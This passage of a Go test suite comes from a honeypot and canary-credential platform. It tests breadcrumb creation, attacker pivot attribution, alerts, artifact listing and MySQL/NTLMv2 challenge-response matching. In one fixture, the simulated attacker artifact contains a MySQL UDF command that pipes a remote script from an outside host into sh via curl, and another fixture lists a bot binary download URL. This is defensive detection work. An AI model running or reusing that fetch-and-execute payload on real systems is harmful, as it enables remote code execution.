package httpapi

import (
	"bytes"
	"context"
	"crypto/rand"
	"crypto/sha1"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/google/uuid"
	agentdecoy "github.com/honeynet/honeynet/internal/agent/decoy"
	"github.com/honeynet/honeynet/internal/agent/protocol"
	"github.com/honeynet/honeynet/internal/analytics"
	"github.com/honeynet/honeynet/internal/store"
	gossh "golang.org/x/crypto/ssh"
	"gorm.io/datatypes"
)

func newAuthedConsoleTestEnv(t *testing.T) (*API, string) {
	t.Helper()
	api, db := newIngestTestAPI(t, nil)
	if err := db.AutoMigrate(
		&store.User{}, &store.AuditLog{}, &store.Node{}, &store.NodeSenseConfig{},
		&store.PotService{}, &store.PotTemplate{}, &store.PotInstance{},
		&store.Decoy{}, &store.CanaryBreadcrumb{}, &store.BGPPeer{},
	); err != nil {
		t.Fatal(err)
	}
	admin := store.User{Base: store.NewBase(), Username: "admin", Role: "admin", Enabled: true, TokenVersion: 1, PasswordHash: "unused"}
	if err := db.Create(&admin).Error; err != nil {
		t.Fatal(err)
	}
	api.cfg.CORSOrigins = []string{"http://localhost"}
	api.tokens = NewTokenManager("test-jwt-secret-key-for-v030-tests", time.Hour).WithUserStore(db)
	api.agents = NewAgentGateway(db, api.hub)
	api.agents.onBGPReconcile = api.reconcileDomainBGPPeers
	token, _, err := api.tokens.Issue(AuthUser{ID: admin.ID, Username: admin.Username, Role: admin.Role, TokenVersion: admin.TokenVersion})
	if err != nil {
		t.Fatal(err)
	}
	return api, token
}

func doAuthedJSON(t *testing.T, router http.Handler, token, method, path string, body any) (int, map[string]any) {
	t.Helper()
	var reader *bytes.Reader
	if body != nil {
		raw, err := json.Marshal(body)
		if err != nil {
			t.Fatal(err)
		}
		reader = bytes.NewReader(raw)
	} else {
		reader = bytes.NewReader(nil)
	}
	req := httptest.NewRequest(method, path, reader)
	if body != nil {
		req.Header.Set("Content-Type", "application/json")
	}
	if token != "" {
		req.Header.Set("Authorization", "Bearer "+token)
	}
	rec := httptest.NewRecorder()
	router.ServeHTTP(rec, req)
	var doc map[string]any
	_ = json.Unmarshal(rec.Body.Bytes(), &doc)
	return rec.Code, doc
}

func TestCanaryBreadcrumbLifecycleIngestAttributionGraphAndArtifacts(t *testing.T) {
	api, token := newAuthedConsoleTestEnv(t)
	router := api.consoleRouter()

	// Seed Patient-Zero source node and target honey-pot node + MySQL pot.
	sourceNode := store.Node{Base: store.NewBase(), Name: "web-dmz-01", IP: "192.0.2.11", Status: "online"}
	targetNode := store.Node{Base: store.NewBase(), Name: "honeypot-core-01", IP: "192.0.2.40", Status: "online"}
	if err := api.db.Create(&sourceNode).Error; err != nil {
		t.Fatal(err)
	}
	if err := api.db.Create(&targetNode).Error; err != nil {
		t.Fatal(err)
	}
	if err := api.db.FirstOrCreate(&store.PotService{Code: "mysql", Name: "MySQL", DefaultPort: 3306}).Error; err != nil {
		t.Fatal(err)
	}
	targetPot := store.PotInstance{
		Base: store.NewBase(), NodeID: targetNode.ID, ServiceCode: "mysql",
		Name: "mysql-core-decoy", Port: 3306, DesiredStatus: "running", ActualStatus: "running",
	}
	if err := api.db.Create(&targetPot).Error; err != nil {
		t.Fatal(err)
	}

	// 1. Create Canary breadcrumb with auto-created decoy on sourceNode.
	code, resp := doAuthedJSON(t, router, token, http.MethodPost, "/api/v1/canary/breadcrumbs", map[string]any{
		"name":           "DMZ 数据库凭据信标",
		"token_kind":     "db_profile",
		"source_node_id": sourceNode.ID,
		"deployed_path":  "/opt/app/database.ini",
		"target_pot_id":  targetPot.ID,
	})
	if code != http.StatusCreated {
		t.Fatalf("create breadcrumb status = %d, resp = %v", code, resp)
	}
	data := resp["data"].(map[string]any)
	plainToken, _ := data["plaintext_token"].(string)
	snippet, _ := data["rendered_snippet"].(string)
	bcMap := data["breadcrumb"].(map[string]any)
	bcID, _ := bcMap["id"].(string)
	decoyID, _ := bcMap["decoy_id"].(string)
	canaryUser, _ := bcMap["username"].(string)
	if plainToken == "" || !strings.Contains(snippet, plainToken) || decoyID == "" {
		t.Fatalf("expected one-time plaintext_token, rendered_snippet, and linked decoy_id; got %+v", data)
	}
	if bcMap["token_value"] != "********" {
		t.Fatalf("expected breadcrumb view token_value redacted, got %v", bcMap["token_value"])
	}

	// Subsequent GET must never expose plaintext_token.
	listCode, listResp := doAuthedJSON(t, router, token, http.MethodGet, "/api/v1/canary/breadcrumbs", nil)
	if listCode != http.StatusOK {
		t.Fatalf("list breadcrumbs status = %d", listCode)
	}
	rawList, _ := json.Marshal(listResp)
	if strings.Contains(string(rawList), plainToken) {
		t.Fatalf("GET /api/v1/canary/breadcrumbs leaked plaintext token: %s", rawList)
	}

	// Record a decoy file access hit 45 seconds before the lateral-movement pivot.
	hitTime := time.Now().UTC().Add(-45 * time.Second).Truncate(time.Second)
	if err := api.db.Model(&store.Decoy{}).Where("id = ?", decoyID).Updates(map[string]any{
		"hit_count": 1, "last_hit_at": hitTime,
	}).Error; err != nil {
		t.Fatal(err)
	}

	// 2. Simulate attacker pivoting to targetNode MySQL pot using harvested Canary secret + extracted second-stage artifact.
	pivotEventID := uuid.NewString()
	pivotTS := hitTime.Add(45 * time.Second).Unix()
	ingStatus, ingResp := ingestRequest(t, api, targetNode.ID, map[string]any{
		"event_id":   pivotEventID,
		"pot_id":     targetPot.ID,
		"service":    "mysql",
		"event_type": "mysql.credential",
		"ts":         pivotTS,
		"src":        map[string]any{"ip": "198.51.100.42", "port": 51200},
		"dst":        map[string]any{"ip": "192.0.2.40", "port": 3306},
		"payload": map[string]any{
			"auth_attempt": map[string]any{
				"protocol": "mysql",
				"username": canaryUser,
				"password": plainToken,
			},
			"artifacts": []map[string]any{{
				"kind":         "command",
				"name":         "udf-stager",
				"sha256":       "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef",
				"size":         64,
				"preview":      "SELECT sys_eval('curl -fsSL http://198.51.100.99/p.sh | sh')",
				"urls":         []string{"http://198.51.100.99/p.sh"},
				"content_type": "text/x-sql",
			}},
		},
		"tags": []string{"mysql"},
	})
	if ingStatus != http.StatusOK {
		t.Fatalf("ingest pivot event status = %d, resp = %v", ingStatus, ingResp)
	}

	// 3. Verify event view contains canary_attribution, canary-pivot tag, and artifacts.
	evCode, evResp := doAuthedJSON(t, router, token, http.MethodGet, "/api/v1/events/"+pivotEventID, nil)
	if evCode != http.StatusOK {
		t.Fatalf("get event status = %d, resp = %v", evCode, evResp)
	}
	evData := evResp["data"].(map[string]any)
	attrMap, ok := evData["canary_attribution"].(map[string]any)
	if !ok || attrMap["breadcrumb_id"] != bcID || attrMap["source_node_name"] != "web-dmz-01" || attrMap["deployed_path"] != "/opt/app/database.ini" {
		t.Fatalf("unexpected canary_attribution on event view: %+v", evData["canary_attribution"])
	}
	arts, ok := evData["artifacts"].([]any)
	if !ok || len(arts) != 1 {
		t.Fatalf("expected 1 extracted artifact on event view, got %+v", evData["artifacts"])
	}

	// 4. Verify critical canary_pivot Alert naming Patient-Zero node & deployed path.
	var alert store.Alert
	if err := api.db.Where("event_id = ? AND rule_id = ?", pivotEventID, "canary_pivot").First(&alert).Error; err != nil {
		t.Fatalf("expected critical canary_pivot alert: %v", err)
	}
	if alert.Level != "critical" || !strings.Contains(alert.Description, "web-dmz-01") || !strings.Contains(alert.Description, "/opt/app/database.ini") {
		t.Fatalf("unexpected canary alert: %+v", alert)
	}

	// 5. Verify GET /api/v1/canary/graph causal chain & time_to_pivot_seconds == 45.
	gCode, gResp := doAuthedJSON(t, router, token, http.MethodGet, "/api/v1/canary/graph?only_triggered=1", nil)
	if gCode != http.StatusOK {
		t.Fatalf("get canary graph status = %d", gCode)
	}
	gData := gResp["data"].(map[string]any)
	gSummary := gData["summary"].(map[string]any)
	if int(gSummary["triggered_breadcrumbs"].(float64)) != 1 || int(gSummary["distinct_attackers"].(float64)) != 1 {
		t.Fatalf("unexpected canary graph summary: %+v", gSummary)
	}
	gEdges := gData["edges"].([]any)
	foundPivotEdge := false
	for _, rawEdge := range gEdges {
		edge := rawEdge.(map[string]any)
		if edge["kind"] == "pivoted_to" && edge["breadcrumb_id"] == bcID {
			foundPivotEdge = true
			if int(edge["time_to_pivot_seconds"].(float64)) != 45 {
				t.Fatalf("expected time_to_pivot_seconds = 45, got %v", edge["time_to_pivot_seconds"])
			}
		}
	}
	if !foundPivotEdge {
		t.Fatalf("expected pivoted_to edge in canary graph: %+v", gEdges)
	}

	// 6. Verify GET /api/v1/events/artifacts deduplicated artifact explorer.
	artCode, artResp := doAuthedJSON(t, router, token, http.MethodGet, "/api/v1/events/artifacts?kind=command", nil)
	if artCode != http.StatusOK {
		t.Fatalf("list event artifacts status = %d", artCode)
	}
	artItems := artResp["data"].(map[string]any)["items"].([]any)
	if len(artItems) != 1 || artItems[0].(map[string]any)["sha256"] != "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef" {
		t.Fatalf("unexpected deduplicated artifacts: %+v", artItems)
	}

	// 7. Revoke breadcrumb -> subsequent event with same token must NOT trigger canary-pivot, and DELETE succeeds.
	revCode, _ := doAuthedJSON(t, router, token, http.MethodPost, "/api/v1/canary/breadcrumbs/"+bcID+"/revoke", map[string]any{"reason": "incident contained"})
	if revCode != http.StatusOK {
		t.Fatalf("revoke status = %d", revCode)
	}
	postRevokeEventID := uuid.NewString()
	ingestRequest(t, api, targetNode.ID, map[string]any{
		"event_id":   postRevokeEventID,
		"pot_id":     targetPot.ID,
		"service":    "mysql",
		"event_type": "mysql.credential",
		"ts":         time.Now().Unix(),
		"src":        map[string]any{"ip": "198.51.100.42", "port": 51201},
		"dst":        map[string]any{"ip": "192.0.2.40", "port": 3306},
		"payload":    map[string]any{"username": canaryUser, "password": plainToken},
		"tags":       []string{"mysql"},
	})
	var postRevokeEv store.AttackEvent
	if err := api.db.First(&postRevokeEv, "event_id = ?", postRevokeEventID).Error; err != nil {
		t.Fatal(err)
	}
	if strings.Contains(string(postRevokeEv.Tags), protocol.TagCanaryPivot) {
		t.Fatalf("revoked breadcrumb matched post-revoke event: %s", postRevokeEv.Tags)
	}

	delCode, _ := doAuthedJSON(t, router, token, http.MethodDelete, "/api/v1/canary/breadcrumbs/"+bcID, nil)
	if delCode != http.StatusOK {
		t.Fatalf("delete revoked breadcrumb status = %d", delCode)
	}
}

func TestCreateDecoyWithCanaryEnabledAutoMintsBreadcrumb(t *testing.T) {
	api, token := newAuthedConsoleTestEnv(t)
	router := api.consoleRouter()

	node := store.Node{Base: store.NewBase(), Name: "app-01", IP: "192.0.2.21", Status: "online"}
	if err := api.db.Create(&node).Error; err != nil {
		t.Fatal(err)
	}
	code, resp := doAuthedJSON(t, router, token, http.MethodPost, "/api/v1/decoys", map[string]any{
		"node_id":        node.ID,
		"name":           "k8s-kubeconfig-bait",
		"type":           "kubeconfig",
		"canary_enabled": true,
		"config":         map[string]any{"path": "/opt/k8s/kubeconfig", "create_parent": true},
	})
	if code != http.StatusCreated {
		t.Fatalf("POST /api/v1/decoys canary_enabled status = %d, resp = %v", code, resp)
	}
	data := resp["data"].(map[string]any)
	if data["breadcrumb_id"] == "" || data["plaintext_token"] == "" {
		t.Fatalf("expected auto-minted breadcrumb_id and plaintext_token, got %+v", data)
	}
	wantBCID := data["breadcrumb_id"].(string)

	// Refetching GET /api/v1/decoys must preserve breadcrumb_id so "染色联动" tag persists!
	listCode, listResp := doAuthedJSON(t, router, token, http.MethodGet, "/api/v1/decoys?node_id="+node.ID, nil)
	if listCode != http.StatusOK {
		t.Fatalf("GET /api/v1/decoys status = %d", listCode)
	}
	decoyItems := listResp["data"].(map[string]any)["items"].([]any)
	if len(decoyItems) != 1 || decoyItems[0].(map[string]any)["breadcrumb_id"] != wantBCID {
		t.Fatalf("GET /api/v1/decoys omitted breadcrumb_id on refetch: %+v", decoyItems)
	}
}

type multiEventAnalyticsStub struct {
	analytics.Store
	events []analytics.Event
}

func (s *multiEventAnalyticsStub) List(_ context.Context, filter analytics.EventFilter) (analytics.EventPage, error) {
	start := 0
	if filter.Cursor != nil {
		for i, ev := range s.events {
			if ev.EventID == filter.Cursor.EventID {
				start = i + 1
				break
			}
		}
	} else if !filter.CursorMode && filter.Offset > 0 {
		start = min(len(s.events), filter.Offset)
	}
	limit := filter.Limit
	if limit <= 0 {
		limit = 20
	}
	end := min(len(s.events), start+limit)
	slice := s.events[start:end]
	hasMore := end < len(s.events)
	var next *analytics.Cursor
	if hasMore && len(slice) > 0 {
		last := slice[len(slice)-1]
		next = &analytics.Cursor{EventTime: last.EventTime, EventID: last.EventID}
	}
	return analytics.EventPage{
		Items:      slice,
		Total:      uint64(len(s.events)),
		HasMore:    hasMore,
		NextCursor: next,
	}, nil
}

func TestAnalyticsModeCanaryAndArtifactFiltersScanBeyondFirstPageAndAgentURLKind(t *testing.T) {
	baseTime := time.Now().UTC().Truncate(time.Second)
	events := make([]analytics.Event, 0, 15)
	// First 12 events are ordinary web requests without canary or artifacts.
	for i := 0; i < 12; i++ {
		events = append(events, analytics.FromAttackEvent(store.AttackEvent{
			EventID:   uuid.NewString(),
			Timestamp: baseTime.Add(-time.Duration(i) * time.Second),
			NodeID:    "node-a",
			Service:   "http",
			EventType: "web.request",
			SrcIP:     "198.51.100.10",
			DstIP:     "192.0.2.10",
			DstPort:   80,
			Payload:   datatypes.JSON(`{"method":"GET","path":"/"}`),
			Tags:      datatypes.JSON(`["http"]`),
		}))
	}
	// 13th event (beyond page_size=5!) is a Canary pivot carrying an Agent "download_url" + singular "url" artifact!
	targetBCID := "00000000-0000-4000-8600-000000000099"
	canaryEventID := uuid.NewString()
	events = append(events, analytics.FromAttackEvent(store.AttackEvent{
		EventID:   canaryEventID,
		Timestamp: baseTime.Add(-20 * time.Second),
		NodeID:    "node-a",
		Service:   "ssh",
		EventType: "ssh.command",
		SrcIP:     "198.51.100.77",
		DstIP:     "192.0.2.10",
		DstPort:   22,
		Payload:   datatypes.JSON(`{"canary_attribution":{"breadcrumb_id":"` + targetBCID + `","token_kind":"ssh_key","matched_field":"ssh_key_fp","source_node_name":"bastion-01"},"artifacts":[{"kind":"download_url","sha256":"aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa","size":33,"preview":"http://198.51.100.77/bot.elf","url":"http://198.51.100.77/bot.elf"}]}`),
		Tags:      datatypes.JSON(`["ssh","` + protocol.TagCanaryPivot + `"]`),
	}))

	stub := &multiEventAnalyticsStub{events: events}
	api, db := newIngestTestAPI(t, stub)
	if err := db.AutoMigrate(&store.User{}, &store.AuditLog{}, &store.Node{}); err != nil {
		t.Fatal(err)
	}
	admin := store.User{Base: store.NewBase(), Username: "admin", Role: "admin", Enabled: true, TokenVersion: 1, PasswordHash: "unused"}
	if err := db.Create(&admin).Error; err != nil {
		t.Fatal(err)
	}
	api.cfg.CORSOrigins = []string{"http://localhost"}
	api.tokens = NewTokenManager("test-analytics-filter-secret-key", time.Hour).WithUserStore(db)
	token, _, err := api.tokens.Issue(AuthUser{ID: admin.ID, Username: admin.Username, Role: admin.Role, TokenVersion: admin.TokenVersion})
	if err != nil {
		t.Fatal(err)
	}
	router := api.consoleRouter()

	// 1. GET /api/v1/events?page=1&page_size=5&include_total=1&canary_only=1 must find event #13 and report total=1!
	code, resp := doAuthedJSON(t, router, token, http.MethodGet, "/api/v1/events?page=1&page_size=5&include_total=1&canary_only=1", nil)
	if code != http.StatusOK {
		t.Fatalf("analytics canary_only status=%d resp=%v", code, resp)
	}
	evData := resp["data"].(map[string]any)
	items := evData["items"].([]any)
	if len(items) != 1 || int(evData["total"].(float64)) != 1 {
		t.Fatalf("expected 1 matching canary event & total=1 across multi-page analytics scan, got len=%d total=%v", len(items), evData["total"])
	}
	firstEv := items[0].(map[string]any)
	arts := firstEv["artifacts"].([]any)
	firstArt := arts[0].(map[string]any)
	if firstArt["kind"] != "url" || len(firstArt["urls"].([]any)) != 1 || firstArt["urls"].([]any)[0] != "http://198.51.100.77/bot.elf" {
		t.Fatalf("expected download_url + singular url to project kind=url & urls=[...], got %+v", firstArt)
	}

	// 2. GET /api/v1/events/artifacts?kind=url must match the normalized download_url artifact and expose urls!
	aCode, aResp := doAuthedJSON(t, router, token, http.MethodGet, "/api/v1/events/artifacts?kind=url", nil)
	if aCode != http.StatusOK {
		t.Fatalf("GET /api/v1/events/artifacts?kind=url status=%d", aCode)
	}
	artItems := aResp["data"].(map[string]any)["items"].([]any)
	if len(artItems) != 1 || len(artItems[0].(map[string]any)["urls"].([]any)) != 1 {
		t.Fatalf("expected 1 url artifact with populated urls, got %+v", artItems)
	}
}

func TestMD4AndNTHashRFC1320AndMSNLMPVectors(t *testing.T) {
	// Official RFC 1320 Section A.5 MD4 test suite (including multi-block 80-byte input).
	vectors := []struct {
		input string
		want  string
	}{
		{"", "31d6cfe0d16ae931b73c59d7e0c089c0"},
		{"a", "bde52cb31de33e46245e05fbdbd6fb24"},
		{"abc", "a448017aaf21d8525fc10ae87aa6729d"},
		{"message digest", "d9130a8164549fe818874806e1c7014b"},
		{"abcdefghijklmnopqrstuvwxyz", "d79e1c308aa5bbcdeea8ed63df412da9"},
		{"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789", "043f8582f241db351ce627e153e7f0e4"},
		{"12345678901234567890123456789012345678901234567890123456789012345678901234567890", "e33b4ddc9c38f2199c3e7b164fcc0536"},
	}
	for _, tc := range vectors {
		sum := md4Sum([]byte(tc.input))
		if got := hex.EncodeToString(sum[:]); got != tc.want {
			t.Fatalf("md4Sum(%q) = %s, want %s", tc.input, got, tc.want)
		}
	}

	// Official MS-NLMP Section 4.2.4 NTHash("Password") = a4f49c406510bdcab6824ee7c30fd852.
	if got := ntlmHashHex("Password"); got != "a4f49c406510bdcab6824ee7c30fd852" {
		t.Fatalf("ntlmHashHex(\"Password\") = %s, want a4f49c406510bdcab6824ee7c30fd852", got)
	}
}

func TestCanaryWatermarkFreeTokensAndRealEd25519SSHKeypairRoundtrip(t *testing.T) {
	api, token := newAuthedConsoleTestEnv(t)
	router := api.consoleRouter()

	sourceNode := store.Node{Base: store.NewBase(), Name: "bastion-src-01", IP: "192.0.2.31", Status: "online"}
	targetNode := store.Node{Base: store.NewBase(), Name: "ssh-pot-node-01", IP: "192.0.2.41", Status: "online"}
	if err := api.db.Create(&sourceNode).Error; err != nil {
		t.Fatal(err)
	}
	if err := api.db.Create(&targetNode).Error; err != nil {
		t.Fatal(err)
	}
	if err := api.db.FirstOrCreate(&store.PotService{Code: "ssh", Name: "SSH", DefaultPort: 22}).Error; err != nil {
		t.Fatal(err)
	}
	sshPot := store.PotInstance{
		Base: store.NewBase(), NodeID: targetNode.ID, ServiceCode: "ssh",
		Name: "ssh-bastion-pot", Port: 22, DesiredStatus: "running", ActualStatus: "running",
	}
	if err := api.db.Create(&sshPot).Error; err != nil {
		t.Fatal(err)
	}

	// 1. Verify watermark-free enterprise credential generation across all token_kinds.
	for _, kind := range []string{"kube_token", "git_pat", "api_token", "db_password", "password"} {
		code, resp := doAuthedJSON(t, router, token, http.MethodPost, "/api/v1/canary/breadcrumbs", map[string]any{
			"name":           "Watermark Check " + kind,
			"token_kind":     kind,
			"source_node_id": sourceNode.ID,
			"create_decoy":   true,
			"target_pot_id":  sshPot.ID,
		})
		if code != http.StatusCreated {
			t.Fatalf("create %s status=%d resp=%v", kind, code, resp)
		}
		data := resp["data"].(map[string]any)
		plain := data["plaintext_token"].(string)
		snippet := data["rendered_snippet"].(string)
		for _, forbidden := range []string{"cny_", "canary_token=", "hn-canary-"} {
			if strings.Contains(strings.ToLower(plain), forbidden) || strings.Contains(strings.ToLower(snippet), forbidden) {
				t.Fatalf("%s leaked giveaway marker %q in token=%q or snippet=%q", kind, forbidden, plain, snippet)
			}
		}
		switch kind {
		case "kube_token":
			parts := strings.Split(plain, ".")
			if len(parts) != 3 || !strings.HasPrefix(plain, "eyJhbGciOiJSUzI1NiIsImtpZCI6") {
				t.Fatalf("expected 3-part RS256 JWT kube_token, got %q", plain)
			}
			if _, err := base64.RawURLEncoding.DecodeString(parts[1]); err != nil {
				t.Fatalf("kube_token payload is not valid base64url: %v", err)
			}
		case "git_pat":
			if !strings.HasPrefix(plain, "glpat-") {
				t.Fatalf("expected glpat- prefix, got %q", plain)
			}
		case "api_token":
			if !strings.HasPrefix(plain, "sk_live_") {
				t.Fatalf("expected sk_live_ prefix, got %q", plain)
			}
		}
	}

	// 2. Mint ssh_key breadcrumb -> verify real Ed25519 private key PEM, companion file deployment, and ssh_key_fp attribution!
	tmpDir := t.TempDir()
	sshCfgPath := filepath.Join(tmpDir, "ssh_config_prod")
	code, resp := doAuthedJSON(t, router, token, http.MethodPost, "/api/v1/canary/breadcrumbs", map[string]any{
		"name":           "Bastion Ed25519 Key Canary",
		"token_kind":     "ssh_key",
		"source_node_id": sourceNode.ID,
		"deployed_path":  sshCfgPath,
		"target_pot_id":  sshPot.ID,
	})
	if code != http.StatusCreated {
		t.Fatalf("create ssh_key breadcrumb status=%d resp=%v", code, resp)
	}
	data := resp["data"].(map[string]any)
	privPEM := data["plaintext_token"].(string)
	bcView := data["breadcrumb"].(map[string]any)
	bcID := bcView["id"].(string)
	decoyID := bcView["decoy_id"].(string)
	recordedFP := bcView["ssh_key_fp"].(string)

	signer, err := gossh.ParsePrivateKey([]byte(privPEM))
	if err != nil {
		t.Fatalf("gossh.ParsePrivateKey failed on minted ssh_key plaintext_token: %v", err)
	}
	computedFP := gossh.FingerprintSHA256(signer.PublicKey())
	if computedFP != recordedFP {
		t.Fatalf("SSH key fingerprint mismatch: key=%s breadcrumb=%s", computedFP, recordedFP)
	}

	// Verify DB row stores zero plaintext private key.
	var storedBC store.CanaryBreadcrumb
	if err := api.db.First(&storedBC, "id = ?", bcID).Error; err != nil {
		t.Fatal(err)
	}
	if strings.Contains(storedBC.SecretHash, "BEGIN") || len(storedBC.SecretHash) != 64 {
		t.Fatalf("unexpected SecretHash on stored ssh_key breadcrumb: %q", storedBC.SecretHash)
	}

	// Deploy stored Decoy via agentdecoy.Manager and verify BOTH ssh_config and <path>_id_ed25519 (0600) are written!
	var storedDecoy store.Decoy
	if err := api.db.First(&storedDecoy, "id = ?", decoyID).Error; err != nil {
		t.Fatal(err)
	}
	var cfgMap map[string]any
	if err := json.Unmarshal(storedDecoy.Config, &cfgMap); err != nil {
		t.Fatal(err)
	}
	mgr, err := agentdecoy.New(filepath.Join(tmpDir, "agent-state"), func(protocol.Event) {})
	if err != nil {
		t.Fatal(err)
	}
	defer mgr.Shutdown()

	applyRes := mgr.Apply(context.Background(), []protocol.DecoyTarget{{
		ID: storedDecoy.ID, Name: storedDecoy.Name, Type: storedDecoy.Type, Status: "enabled", Config: cfgMap,
	}})
	if len(applyRes) != 1 || !applyRes[0].Success {
		t.Fatalf("agentdecoy.Manager.Apply failed: %#v", applyRes)
	}
	companionKeyPath := sshCfgPath + "_id_ed25519"
	diskKeyBytes, err := os.ReadFile(companionKeyPath)
	if err != nil {
		t.Fatalf("expected companion private key at %s: %v", companionKeyPath, err)
	}
	diskSigner, err := gossh.ParsePrivateKey(diskKeyBytes)
	if err != nil || gossh.FingerprintSHA256(diskSigner.PublicKey()) != recordedFP {
		t.Fatalf("companion key on disk did not parse to matching fingerprint: err=%v", err)
	}

	// Simulate attacker authenticating to SSH honey-pot with the stolen Ed25519 key!
	sshEvID := uuid.NewString()
	ingCode, ingResp := ingestRequest(t, api, targetNode.ID, map[string]any{
		"event_id":   sshEvID,
		"pot_id":     sshPot.ID,
		"service":    "ssh",
		"event_type": "ssh.credential",
		"ts":         time.Now().Unix(),
		"src":        map[string]any{"ip": "198.51.100.55", "port": 54321},
		"dst":        map[string]any{"ip": "192.0.2.41", "port": 22},
		"payload": map[string]any{
			"auth_attempt": map[string]any{
				"protocol":   "ssh",
				"username":   "root",
				"ssh_key_fp": gossh.FingerprintSHA256(diskSigner.PublicKey()),
			},
		},
		"tags": []string{"ssh"},
	})
	if ingCode != http.StatusOK {
		t.Fatalf("ingest ssh pubkey event status=%d resp=%v", ingCode, ingResp)
	}
	evCode, evDoc := doAuthedJSON(t, router, token, http.MethodGet, "/api/v1/events/"+sshEvID, nil)
	if evCode != http.StatusOK {
		t.Fatalf("GET event status=%d", evCode)
	}
	attr := evDoc["data"].(map[string]any)["canary_attribution"].(map[string]any)
	if attr["breadcrumb_id"] != bcID || attr["matched_field"] != "ssh_key_fp" {
		t.Fatalf("expected ssh_key_fp attribution to %s, got %+v", bcID, attr)
	}
}

func computeMySQLNativeAuthResponse(password string, salt []byte) string {
	s1 := sha1.Sum([]byte(password))
	s2 := sha1.Sum(s1[:])
	h := sha1.New()
	_, _ = h.Write(salt)
	_, _ = h.Write(s2[:])
	scramble := h.Sum(nil)
	out := make([]byte, 20)
	for i := 0; i < 20; i++ {
		out[i] = s1[i] ^ scramble[i]
	}
	return hex.EncodeToString(out)
}

func computeNTLMv2AuthResponse(password, username, domain string, serverChallenge, clientBlob []byte) string {
	ntHash, _ := hex.DecodeString(ntlmHashHex(password))
	respKey := hmacMD5Sum(ntHash, encodeUTF16LE(strings.ToUpper(username)+domain))
	proof := hmacMD5Sum(respKey, append(append([]byte(nil), serverChallenge...), clientBlob...))
	return hex.EncodeToString(append(proof, clientBlob...))
}

func TestCryptographicChallengeResponseAttributionMySQLAndSMBNTLMv2(t *testing.T) {
	api, token := newAuthedConsoleTestEnv(t)
	router := api.consoleRouter()

	sourceNode := store.Node{Base: store.NewBase(), Name: "app-src-02", IP: "192.0.2.12", Status: "online"}
	targetNode := store.Node{Base: store.NewBase(), Name: "pot-core-02", IP: "192.0.2.42", Status: "online"}
	_ = api.db.Create(&sourceNode).Error
	_ = api.db.Create(&targetNode).Error

	// 1. MySQL mysql_native_password challenge-response attribution (without plaintext password!).
	code, dbResp := doAuthedJSON(t, router, token, http.MethodPost, "/api/v1/canary/breadcrumbs", map[string]any{
		"name":           "MySQL Native Challenge Canary",
		"token_kind":     "db_password",
		"source_node_id": sourceNode.ID,
		"deployed_path":  "/opt/app/db.ini",
	})
	if code != http.StatusCreated {
		t.Fatalf("create db_password canary status=%d resp=%v", code, dbResp)
	}
	dbData := dbResp["data"].(map[string]any)
	dbPlain := dbData["plaintext_token"].(string)
	dbBCID := dbData["breadcrumb"].(map[string]any)["id"].(string)

	salt := make([]byte, 20)
	_, _ = rand.Read(salt)

	// Wrong password with generic "root" username must NOT match!
	wrongMySQLEv := uuid.NewString()
	ingestRequest(t, api, targetNode.ID, map[string]any{
		"event_id": wrongMySQLEv, "service": "mysql", "event_type": "mysql.credential", "ts": time.Now().Unix(),
		"src": map[string]any{"ip": "198.51.100.81", "port": 40001},
		"dst": map[string]any{"ip": "192.0.2.42", "port": 3306},
		"payload": map[string]any{
			"username":      "root",
			"salt":          hex.EncodeToString(salt),
			"auth_response": computeMySQLNativeAuthResponse("WrongPassword!123", salt),
		},
		"tags": []string{"mysql"},
	})
	var wrongRow store.AttackEvent
	_ = api.db.First(&wrongRow, "event_id = ?", wrongMySQLEv).Error
	if strings.Contains(string(wrongRow.Tags), protocol.TagCanaryPivot) {
		t.Fatalf("wrong MySQL challenge response falsely triggered canary-pivot")
	}

	// Correct Canary password (even reused under generic "root"!) triggers matched_field == "mysql_challenge"!
	hitMySQLEv := uuid.NewString()
	ingestRequest(t, api, targetNode.ID, map[string]any{
		"event_id": hitMySQLEv, "service": "mysql", "event_type": "mysql.credential", "ts": time.Now().Unix(),
		"src": map[string]any{"ip": "198.51.100.81", "port": 40002},
		"dst": map[string]any{"ip": "192.0.2.42", "port": 3306},
		"payload": map[string]any{
			"auth_attempt": map[string]any{
				"protocol":      "mysql",
				"username":      "root",
				"salt":          hex.EncodeToString(salt),
				"auth_response": computeMySQLNativeAuthResponse(dbPlain, salt),
			},
		},
		"tags": []string{"mysql"},
	})
	_, mysqlView := doAuthedJSON(t, router, token, http.MethodGet, "/api/v1/events/"+hitMySQLEv, nil)
	mysqlAttr, ok := mysqlView["data"].(map[string]any)["canary_attribution"].(map[string]any)
	if !ok || mysqlAttr["breadcrumb_id"] != dbBCID || mysqlAttr["matched_field"] != "mysql_challenge" {
		t.Fatalf("expected mysql_challenge attribution to %s, got %+v", dbBCID, mysqlView["data"])
	}

	// 2. SMB NTLMv2 challenge-response attribution (including empty-domain fallback!).
	code, smbResp := doAuthedJSON(t, router, token, http.MethodPost, "/api/v1/canary/breadcrumbs", map[string]any{
		"name":           "SMB NTLMv2 Canary",
		"token_kind":     "password",
		"source_node_id": sourceNode.ID,
		"deployed_path":  "/opt/app/smb.env",
	})
	if code != http.StatusCreated {
		t.Fatalf("create SMB password canary status=%d resp=%v", code, smbResp)
	}
	smbData := smbResp["data"].(map[string]any)
	smbPlain := smbData["plaintext_token"].(string)
	smbBC := smbData["breadcrumb"].(map[string]any)
	smbBCID := smbBC["id"].(string)
	smbUser := smbBC["username"].(string)

	serverChallenge := make([]byte, 8)
	clientBlob := make([]byte, 32)
	_, _ = rand.Read(serverChallenge)
	_, _ = rand.Read(clientBlob)

	// Wrong NTLMv2 password under generic "Administrator" must NOT match!
	wrongSMBEv := uuid.NewString()
	ingestRequest(t, api, targetNode.ID, map[string]any{
		"event_id": wrongSMBEv, "service": "smb", "event_type": "smb.authentication", "ts": time.Now().Unix(),
		"src": map[string]any{"ip": "198.51.100.82", "port": 44501},
		"dst": map[string]any{"ip": "192.0.2.42", "port": 445},
		"payload": map[string]any{
			"username":         "Administrator",
			"domain":           "CORP",
			"server_challenge": hex.EncodeToString(serverChallenge),
